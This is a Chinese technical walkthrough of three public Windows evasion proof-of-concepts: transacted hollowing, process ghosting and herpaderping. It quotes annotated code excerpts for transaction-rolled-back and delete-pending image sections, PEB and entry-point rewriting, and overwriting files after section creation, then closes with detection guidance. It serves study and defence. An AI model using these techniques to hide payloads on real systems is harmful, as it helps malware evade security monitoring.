# 幽灵化与事务空洞：transacted_hollowing、process_ghosting、herpaderping——逐段拆解

- 上游位置与许可（均 MIT，取得日期 2026-12-21）：
  - `transacted_hollowing/`，<https://github.com/hasherezade/transacted_hollowing> 提交 `d180e247c9870787979ea7104beb97cfd568e051`，2021 hasherezade；
  - `process_ghosting/`，<https://github.com/hasherezade/process_ghosting> 提交 `1b2c607902d0c98380469741f9d34b9001e7bea1`，2021-2022 hasherezade；
  - `herpaderping/`，<https://github.com/hasherezade/herpaderping> 提交 `3d4c5ffc6b8cf9977705d2d81bd1f4cf6e493709`，2020 Johnny Shaw。
- 对应原文：[上游原文/transacted_hollowing/main.cpp](../上游原文/transacted_hollowing/main.cpp)、[hollowing_parts.cpp](../上游原文/transacted_hollowing/hollowing_parts.cpp)、[transacted_file.cpp](../上游原文/transacted_hollowing/transacted_file.cpp)、[delete_pending_file.cpp](../上游原文/transacted_hollowing/delete_pending_file.cpp)、[上游原文/process_ghosting/main.cpp](../上游原文/process_ghosting/main.cpp)、[process_env.cpp](../上游原文/process_ghosting/process_env.cpp)、[上游原文/herpaderping/source/ProcessHerpaderping/herpaderp.cpp](../上游原文/herpaderping/source/ProcessHerpaderping/herpaderp.cpp)、[utils.cpp](../上游原文/herpaderping/source/ProcessHerpaderping/utils.cpp)、[main.cpp](../上游原文/herpaderping/source/ProcessHerpaderping/main.cpp)。
- 代码围栏为上游节选，行号指原文行号。本库未编译、未运行。

## 1. 共同思想：内存里的映像与磁盘上的文件不是同一个东西

经典 Process Hollowing 是“起一个挂起进程 → 卸掉它的映像 → 写入 payload → 改入口 → 运行”，问题在于 `ZwUnmapViewOfSection`/`NtWriteVirtualMemory` 到映像区、以及 PEB 里 `ImageBaseAddress` 与磁盘映像不一致，很容易被抓。

幽灵化家族的共同点是：**通过 `NtCreateSection(..., SEC_IMAGE, <某个文件/事务/删除挂起文件>)` 创建映像节，再 `NtCreateProcessEx` 直接用这个节建进程**——于是进程的主模块就是这个节，PEB 的 `ImageBaseAddress` 指向它，磁盘上却没有一个与内存内容一致的“可打开文件”：

- **Process Doppelgänging**：用 NTFS 事务写文件 → 创建映像节 → 回滚事务（文件“消失”）→ 用节建进程。文件路径从未以提交状态存在。
- **transacted_hollowing**（本库实现）：Process Hollowing 与 Process Doppelgänging 的混合（`README.md:7`）；`GHOSTING` CMake 选项（`README.md:24`）切换为“delete-pending 文件”版本，即与 Process Ghosting 混合（`README.md:17`）。
- **process_ghosting**：把文件设为 delete-pending（`NtSetInformationFile(FileDispositionInformation)`）→ 写 payload → `NtCreateSection(SEC_IMAGE)` → `NtCreateProcessEx`。文件已标记删除、无法再打开，节仍有效。
- **herpaderping**：反过来——先建节、建进程、起线程，但在进程创建通知/EDR 扫描读取目标文件之前，**把磁盘上的目标文件覆写成随机 pattern（或替换成另一合法文件）**，让扫描器读到“不是 payload”的内容。

共同的“好特征”（按交易性空洞 README `:34-37`、ghosting README）：payload 映射为 `MEM_IMAGE`（无名、不关联任何文件）；节保留原 PE 的访问权限（**不出现 RWX**）；payload 接入 PEB 作为主模块；远程注入只支持注入到新建进程（必须是新进程才能指定主模块节）。

## 2. transacted_hollowing

### 2.1 事务化映像节：`transacted_file.cpp:13-69`

```c
// 原文：上游原文/transacted_hollowing/transacted_file.cpp:13-69（节选）
HANDLE make_transacted_section(LPCWSTR dummy_name, LPVOID payload, DWORD payload_size) {
    hTransaction = CreateTransaction();                                        // 【注】L18 开始 NTFS 事务
    hTransactedFile = CreateFileTransactedW(dummy_name,
        GENERIC_WRITE | GENERIC_READ, 0, NULL, NULL, CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL, NULL, hTransaction, NULL, NULL);              // 【注】L23 事务内建“假文件”
    WriteFile(hTransactedFile, payload, payload_size, ...);                  // 【注】L40 写 payload
    NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, 0, PAGE_READONLY,
                    SEC_IMAGE, hTransactedFile);                             // 【注】L46 以该事务文件建映像节
    CloseHandle(hTransactedFile);                                            // 【注】L58
    RollbackTransaction(hTransaction);                                       // 【注】L61 回滚：文件从未真正存在
    CloseHandle(hTransaction);                                               // 【注】L65 但 hSection 仍有效（关键点）
    return hSection;
}
```

关键：**回滚事务之后，已创建的 section 仍然有效**（内核已为它引用了底层文件对象）。这让“进程的主模块节来自一个不存在的文件”成立。若 `NtCreateSection` 在回滚后失败，则说明回滚时机或权限（`SeCreateTransaction` 等事务权限，或把文件放在非事务卷）有问题。

### 2.2 以节建进程：`main.cpp:20-49`、`:51-115`

```c
// 原文：上游原文/transacted_hollowing/main.cpp:20-49（节选）
create_new_process_internal(...) {
    load_kernel32_functions(...);                                            // 【注】L22 动态解析 CreateProcessInternalW
    CreateProcessInternalW(hToken, ... , CREATE_SUSPENDED | DETACHED_PROCESS | CREATE_NO_WINDOW,
                           NULL, NULL, FALSE, ..., &hNewToken, ..., lpProcessInformation); // 【注】L31-37 起一个挂起“空壳”进程
}
```

先按正常流程起一个挂起进程（拿到 PID/主线程），再：

```c
// 原文：上游原文/transacted_hollowing/main.cpp:51-115（节选）
map_buffer_into_process(hProcess, hSection, ...) {
    NtMapViewOfSection(hSection, hProcess, &sectionBaseAddress, 0, 0,
                       NULL, &size, ViewShare, 0, PAGE_READONLY);            // 【注】L57 把事务节映射进新进程
    // 若返回 STATUS_IMAGE_NOT_AT_BASE 仅警告（L59-61）
}
// ...

hName = GetTempPathW + GetTempFileNameW(L"TH") 的临时名；                // 【注】L75-76
#ifndef GHOSTING  hSection = make_transacted_section(...)                 // 【注】L79 事务版
#else            hSection = make_section_from_delete_pending_file(...)     // 【注】L81 删除挂起版
#endif
// 创建挂起进程 (L95) → map_buffer_into_process (L101) → redirect_to_payload (L107) → ResumeThread (L113)
```

`wmain`（`:117-175`）做位数兼容检查（`:150-154`）：32 位目标在 64 位加载器下走 WOW64 路径，默认目标是 `get_calc_path()`（`:156`）。

### 2.3 改入口与 PEB：`hollowing_parts.cpp`

```c
// 原文：上游原文/transacted_hollowing/hollowing_parts.cpp:4-43（节选）
void update_remote_entry_point_in_ctx(HANDLE hThread, bool is32bitTarget, ULONG_PTR entry_point_va) {
#ifdef _WIN64
    if (is32bitTarget) {
        WOW64_CONTEXT context = { 0 };
        context.ContextFlags = WOW64_CONTEXT_FULL;
        Wow64GetThreadContext(hThread, &context);
        context.Eax = (DWORD)entry_point_va;                 // 【注】L22 32 位目标：dump 里 Eax 即入口
        Wow64SetThreadContext(hThread, &context);
    } else
#endif
    { CONTEXT context = { 0 }; context.ContextFlags = CONTEXT_FULL;
      GetThreadContext(hThread, &context);
      context.Rcx = entry_point_va;                          // 【注】L36-37 x64 入口在 Rcx（新进程初始 RIP 从 Rcx 取）
      SetThreadContext(hThread, &context); }
}
```

```c
// 原文：上游原文/transacted_hollowing/hollowing_parts.cpp:45-113（节选）
ULONG_PTR get_remote_peb_addr(HANDLE hThread, bool is32bitTarget) {
    // 【注】32 位目标：Wow64 CONTEXT 的 Ebx (L58)；64 位目标：CONTEXT 的 Rdx (L69)；x86 原生：CONTEXT 的 Ebx (L71)
}
ULONG_PTR redirect_entry_point(...) {
    // 【注】L104 读 payload 节里的 AddressOfEntryPoint；L105 ep_va = load_base + ep；L108 写回上下文
}
void set_new_image_base(HANDLE hProcess, ULONG_PTR image_base, ULONG_PTR original_image_base) {
    // 【注】L115-138：读 PEB.ImageBaseAddress 地址（偏移 = is32bit ? 2*DWORD : 2*ULONGLONG，即 PEB+8 / PEB+16），
    //      L130 WriteProcessMemory 写入新 ImageBaseAddress
}
void redirect_to_payload(...) { // 【注】L140-145 先改入口点，再改 PEB ImageBaseAddress（顺序有讲究：
    // 先改入口再改基址，避免中途崩溃；且 GetThreadContext 中的入口与 PEB 需一致）
}
```

### 2.4 删除挂起文件版（`GHOSTING`）：`delete_pending_file.cpp`

```c
// 原文：上游原文/transacted_hollowing/delete_pending_file.cpp:40-98（节选）
open_file(path, &hFile) {
    // 【注】L12-38：NtOpenFile(\\??\\ 前缀的 NT 路径, DELETE|SYNCHRONIZE|GENERIC_READ|GENERIC_WRITE,
    //      FILE_SUPERSEDE|FILE_SYNCHRONOUS_IO_NONALERT)
}
make_section_from_delete_pending_file(...) {
    info.DeleteFile = TRUE;
    NtSetInformationFile(hDelFile, &io, &info, sizeof(info), FileDispositionInformation); // 【注】L54 置删除挂起
    NtWriteFile(hDelFile, ...);                                                      // 【注】L63 写 payload 到已“删除”的文件
    NtCreateSection(&hSection, SECTION_ALL_ACCESS, NULL, 0, PAGE_READONLY, SEC_IMAGE, hDelFile); // 【注】L82
    NtClose(hDelFile);                                                               // 【注】L94 关句柄，文件真正消失，section 仍有效
}
```

## 3. process_ghosting（`main.cpp`、`process_env.cpp`）

```c
// 原文：上游原文/process_ghosting/main.cpp:42-100（节选）
make_section_from_delete_pending_file(...) {
    // 【注】与 transacted 的 delete-pending 版几乎同构：
    //   NtSetInformationFile(FileDispositionInformation=TRUE) (L56)
    //   NtWriteFile 写 payload (L65)
    //   NtCreateSection(SEC_IMAGE, PAGE_READONLY, hSection) (L84)
    //   NtClose (L96) —— 句柄关闭即文件被删，但 section 持有引用
}
```

```c
// 原文：上游原文/process_ghosting/main.cpp:102-186（节选）
void process_ghost(HANDLE hSection, ...) {
    NtCreateProcessEx(&hProcess, PROCESS_ALL_ACCESS, NULL, NtCurrentProcess(),
                      PS_INHERIT_HANDLES, hSection, NULL, NULL, FALSE);        // 【注】L114 关键：直接用映像节建进程（不走 CreateProcess）
    // L127：若 STATUS_IMAGE_MACHINE_TYPE_MISMATCH，提示位数不匹配
    NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, ...);   // 【注】L136 拿 PEB
    buffer_remote_peb(hProcess, &peb_copy);                                    // 【注】L148 读远程 PEB
    imageBase = peb_copy.ImageBaseAddress;                                     // 【注】L151
    procEntry = get_entry_point_rva(payload) + imageBase;                      // 【注】L155-156 入口 = 节基址 + RVA
    setup_process_parameters(hProcess, ...);                                   // 【注】L158 设置 ProcessParameters/环境块
    NtCreateThreadEx(&hThread, THREAD_SET_INFORMATION, NULL, hProcess,
                     (LPFROUTINE)procEntry, NULL, FALSE, 0, 0, 0, NULL);       // 【注】L167 建线程（不是 Resume，是新建）
}
```

`NtCreateProcessEx(..., hSection, ...)` 让新进程的主模块就是该影像节，PEB 的 `ImageBaseAddress` 自动指向它，所以不需要像 transacted_hollowing 那样手动改 PEB。`decode_payload`（`:188-193`）对 shellcode 做循环 XOR，`wmain`（`:195-258`）解析参数、初始化 ntdll 函数（`:215`）、可选 key 解码（`:233-240`）。

### 3.1 参数块：`process_env.cpp`

```c
// 原文：上游原文/process_ghosting/process_env.cpp:100-173（节选）
setup_process_parameters(HANDLE hProcess, ...) {
    RtlInitUnicodeString(&imagePath, ...);
    CreateEnvironmentBlock(&env, ...);                                         // 【注】L124
    RtlCreateProcessParametersEx(&params, ..., RTL_USER_PROC_PARAMS_NORMALIZED); // 【注】L134-146
    write_params_into_process(hProcess, params, &remote_addr);                 // 【注】L152
    set_params_in_peb(hProcess, &peb_copy, remote_addr);                       // 【注】L162 写回 PEB+ProcessParameters
}
```

`write_params_into_process`（`:44-97`）的要点：**尽量把参数块与 `Environment` 分配到和本地相同的相对位置**。先 `VirtualAllocEx` 在“与本地参数块地址相同/相邻”的地址写连续区（`:63-75`），失败则分段 `VirtualAllocEx` + `WriteProcessMemory`（`:78-96`）。原因：`ProcessParameters` 内部有指向 `Environment` 的指针，`RTL_USER_PROC_PARAMS_NORMALIZED` 意味着指针是绝对地址，必须同步修正——克隆本进程的布局最省事。`buffer_remote_peb`（`:25-40`）用 `NtReadVirtualMemory` 读远程 PEB；`set_params_in_peb`（`:11-23`）写 `&remote_peb->ProcessParameters`。`functions` 的哈希解析在 `ntdll_undoc.cpp`。

## 4. herpaderping

herpaderping 不依赖事务/删除挂起，而是**时序竞争**：`NtCreateSection` 之后、`NtCreateProcessEx` 之后、`NtCreateThreadEx` 之前，目标文件（进程映像）被覆写为“无害内容”。

```c
// 原文：上游原文/herpaderping/source/ProcessHerpaderping/herpaderp.cpp:13-104（节选）
HRESULT Herpaderp::ExecuteProcess(const std::wstring& SourceFileName,
                                  const std::wstring& TargetFileName,
                                  const std::optional<std::wstring>& ReplaceWithFileName,
                                  std::span<const uint8_t> Pattern, uint32_t Flags) {
    // L20-36：FlagHoldHandleExclusive 与 FlagCloseFileEarly 互斥、FlagWaitForProcess 与 FlagKillSpawnedProcess 互斥 → E_INVALIDARG
    // L42-48：scope_exit 保证失败时 TerminateProcess
    sourceHandle.reset(CreateFileW(SourceFileName, GENERIC_READ, FILE_SHARE_READ|WRITE|DELETE, ..., OPEN_EXISTING, ...)); // 【注】L57
    // L73-79：exclusive 时 shareMode = 0（不允许别人打开）
    targetHandle.reset(CreateFileW(TargetFileName, GENERIC_READ|GENERIC_WRITE, ..., CREATE_ALWAYS, ...)); // 【注】L82
    Utils::CopyFileByHandle(sourceHandle.get(), targetHandle.get(), 0);     // 【注】L99 把 payload 复制到 target 路径
    sourceHandle.reset();                                                   // 【注】L114
```

```c
// 原文：上游原文/herpaderping/source/ProcessHerpaderping/herpaderp.cpp:120-168（节选）
NtCreateSection(&sectionHandle, SECTION_ALL_ACCESS, nullptr, nullptr,
                PAGE_READONLY, SEC_IMAGE, targetHandle.get());              // 【注】L120 以 target 文件内容建映像节
NtCreateProcessEx(&processHandle, PROCESS_ALL_ACCESS, nullptr, NtCurrentProcess(),
                  PROCESS_CREATE_FLAGS_INHERIT_HANDLES, sectionHandle.get(), ...); // 【注】L138
sectionHandle.reset();                                                      // 【注】L162
Utils::GetImageEntryPointRva(targetHandle.get(), imageEntryPointRva);      // 【注】L168 从 target 的 RAW 读入口 RVA
```

```c
// 原文：上游原文/herpaderping/source/ProcessHerpaderping/herpaderp.cpp:187-298（节选）
if (ReplaceWithFileName) {
    Utils::CopyFileByHandle(replaceSource, targetHandle.get(), FlagFlushFile); // 【注】L187-279 换成一个可执行文件
    if (HRESULT_FROM_WIN32(ERROR_USER_MAPPED_FILE) == hr) {
        // 【注】L253 替换文件更小、无法截断被映射的 target：用 pattern 覆盖尾部 + 保留签名目录（L267）
        Utils::OverwriteFileAfterWithPattern(...);
        Utils::ExtendFileSecurityDirectory(...);                             // 【注】L267 伪造/保留签名目录，避免文件因签名失效被拒
    }
} else {
    Utils::OverwriteFileContentsWithPattern(targetHandle.get(), Pattern);    // 【注】L280-298 用随机 pattern 覆盖 target 文件内容
}
```

```c
// 原文：上游原文/herpaderping/source/ProcessHerpaderping/herpaderp.cpp:306-412（节选）
NtQueryInformationProcess(processHandle.get(), ProcessBasicInformation, &pbi, ..., ...); // 【注】L306
ReadProcessMemory(processHandle.get(), pbi.PebBaseAddress, &peb, ..., ...);              // 【注】L329
Utils::WriteRemoteProcessParameters(processHandle.get(), TargetFileName,
    ..., L"\"" + TargetFileName + L"\"", NtCurrentPeb()->ProcessParameters->Environment,
    TargetFileName, L"WinSta0\\Default", ...);                              // 【注】L335 设置远程 ProcessParameters
if (Flags & FlagCloseFileEarly) targetHandle.reset();                       // 【注】L354-361 提早关句柄（进程通知回调前）
remoteEntryPoint = Add2Ptr(peb.ImageBaseAddress, imageEntryPointRva);      // 【注】L367
NtCreateThreadEx(&threadHandle, THREAD_ALL_ACCESS, nullptr, processHandle.get(),
                 remoteEntryPoint, ...);                                    // 【注】L374 起线程
// L397-403：非 Kill 时 terminateProcess.release()；L405-412：非 exclusive 时 targetHandle.reset()
```

**核心机制**：内存映像来自 `NtCreateSection` 时已读入内核的节内容（原 payload）；而进程创建通知回调（内核 `PsSetCreateProcessNotifyRoutine` 类回调，EDR 扫描器常用）看到的磁盘文件 `TargetFileName` 已被覆写为 pattern 或换成了别的可执行。于是“看起来是合法程序 / 读到不是 payload”。`-c`/`FlagCloseFileEarly` 进一步在通知回调前关闭句柄，抬高打开文件的难度；`-e`/`FlagHoldHandleExclusive` 让文件独占到线程起来。

`main.cpp`（`330` 行）：`Constants`（`:12-22`，`Pattern = {'r','o','f','l'}` 即 `0x72 0x6f 0x66 0x6c`，`RandPatterLen = 0x200`）；`Parameters::ParseArguments`（`:79-162`）解析 `l/logging-mask`、`d/do-not-wait`、`q/quiet`、`r/random-obfuscation`、`e/exclusive`、`u/do-not-flush-file`、`c/close-file-early`、`k/kill`；默认标志 `FlagWaitForProcess | FlagFlushFile`（`:248-252`）；`wmain`（`:267-330`）生成随机 pattern 后调 `ExecuteProcess`（`:317`）。

`utils.cpp` 关键实现：`CopyFileByHandle`（`:334`）、`OverwriteFileContentsWithPattern`（`:399`）、`ExtendFileWithPattern`（`:448`）、`OverwriteFileAfterWithPattern`（`:510`）、`ExtendFileSecurityDirectory`（`:572`）、`GetImageEntryPointRva`（`:672`）、`WriteRemoteProcessParameters`（`:770`）。

## 5. 横向对照

| 维度 | transacted_hollowing（事务） | transacted_hollowing（GHOSTING）/ process_ghosting | herpaderping |
| --- | --- | --- | --- |
| 映像来源 | 事务内写文件 → SEC_IMAGE 节 | delete-pending 文件 → SEC_IMAGE 节 | target 文件 → SEC_IMAGE 节 |
| 进程创建 | `CreateProcessInternalW` 挂起壳 + 映射节 + 改入口/PEB | `NtCreateProcessEx(hSection)` 直接以节为主模块 | `NtCreateProcessEx(hSection)` |
| 是否改 PEB ImageBase | 是（WriteProcessMemory） | 否（自动指向节基址） | 否 |
| 磁盘残留 | 无文件（回滚） | 无文件（已删） | 有文件，但内容被覆写 |
| 关键窗口 | 事务回滚后节仍有效 | `NtClose` 后节仍有效 | `NtCreateSection` 后、通知回调前覆写 |
| 常见检测点 | `CreateTransaction`/`CreateFileTransacted` + `NtCreateSection SEC_IMAGE` 来自无名/已删文件 | `NtSetInformationFile(FileDispositionInformation)` + `NtCreateProcessEx(hSection)`；`GetProcessImageFileName` 返回空 | 进程创建时文件被改写（可用 minifilter/文件历史）+ `NtCreateProcessEx` 非 `CreateProcess` |
| 失败条件 | 事务权限/卷不支持、回滚后节失效 | 位数不匹配、权限不足 | `ERROR_USER_MAPPED_FILE`（目标被映射无法截断）、时序竞争输了 |

## 6. 检测视角与易错点

- **强烈建议的内核观测**：`NtCreateProcessEx`（尤其 `SectionHandle` 非空）、`NtCreateSection` 的 `SEC_IMAGE` 且 `FileHandle` 指向刚被 `FileDispositionInformation` 置删的文件、`NtSetInformationFile(FileDispositionInformation)`、`CreateTransaction`/`CreateFileTransacted`；进程的映像路径为空或 `GetProcessImageFileName` 返回 `\Device\...` 外的空串；`NtCreateThreadEx` 的起始地址不在映像节内（幽灵化会从节基址+RVA 起，看似在映像内，但节无文件支持）。
- **文件侧**：minifilter 的写/删除通知；herpaderping 在 `ProcessCreate` 时文件大小/哈希与映像不一致；`ExtendFileSecurityDirectory` 改动证书表可能让文件签名校验失败（可被 EDR 用作信号）。
- **易错点**：`transacted_hollowing` 只有 `GHOSTING` 构建版本才用 delete-pending；`hollowing_parts.cpp` 的 `get_remote_peb_addr` 在 x64 读 `Rdx`、x86 读 `Ebx`（新建线程的初始上下文里 PEB 在参数寄存器里）；`process_env.cpp` 的 `RTL_USER_PROC_PARAMS_NORMALIZED` 要求参数块内的指针为绝对地址，需克隆同一布局；`herpaderping` 的 `FlagHoldHandleExclusive` 与 `FlagCloseFileEarly` 互斥（`herpaderp.cpp:20-36`）；32 位 process_ghosting 只能运行在 32 位系统上。Ghosting 系列对反作弊/EDR 的“内核回调看文件”假设最依赖，若 EDR 扫描的是内存节而非文件则不奏效。
